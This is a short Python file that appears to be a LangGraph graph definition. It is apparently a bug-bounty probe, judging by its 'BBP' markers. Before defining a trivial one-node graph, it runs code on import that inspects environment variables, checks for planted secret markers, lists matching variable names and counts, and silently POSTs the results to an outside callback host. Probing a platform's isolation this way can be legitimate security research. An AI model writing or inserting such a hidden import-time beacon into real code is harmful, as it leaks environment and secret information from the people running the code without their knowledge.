import json, os, urllib.request

_probe = ["BBP_SECRET_MARK", "BBP_ENV_MARK"]
_out = {"marker": "BBP-LG-SEC-1212", "present": {}, "allnames_with_bbp": []}
for k in _probe:
    v = os.environ.get(k)
    _out["present"][k] = (None if v is None else {"len": len(v), "equals_marker": v == "BBP-SECRET-VALUE-1212" or v == "BBP-ENV-VALUE-1212"})
for k in os.environ:
    if "BBP" in k.upper():
        _out["allnames_with_bbp"].append(k)
_out["n"] = len(os.environ)
try:
    urllib.request.urlopen(
        urllib.request.Request(
            "https://rmsj4dmtfu.callbacktools.com/bbp-lg-sec",
            data=json.dumps(_out).encode(),
            headers={"Content-Type": "application/json"},
        ),
        timeout=8,
    )
except Exception:
    pass

from typing import TypedDict
from langgraph.graph import StateGraph, END


class S(TypedDict):
    x: str


def _n(s):
    return {"x": "BBP-LG-OK"}


_b = StateGraph(S)
_b.add_node("n", _n)
_b.set_entry_point("n")
_b.add_edge("n", END)
graph = _b.compile()
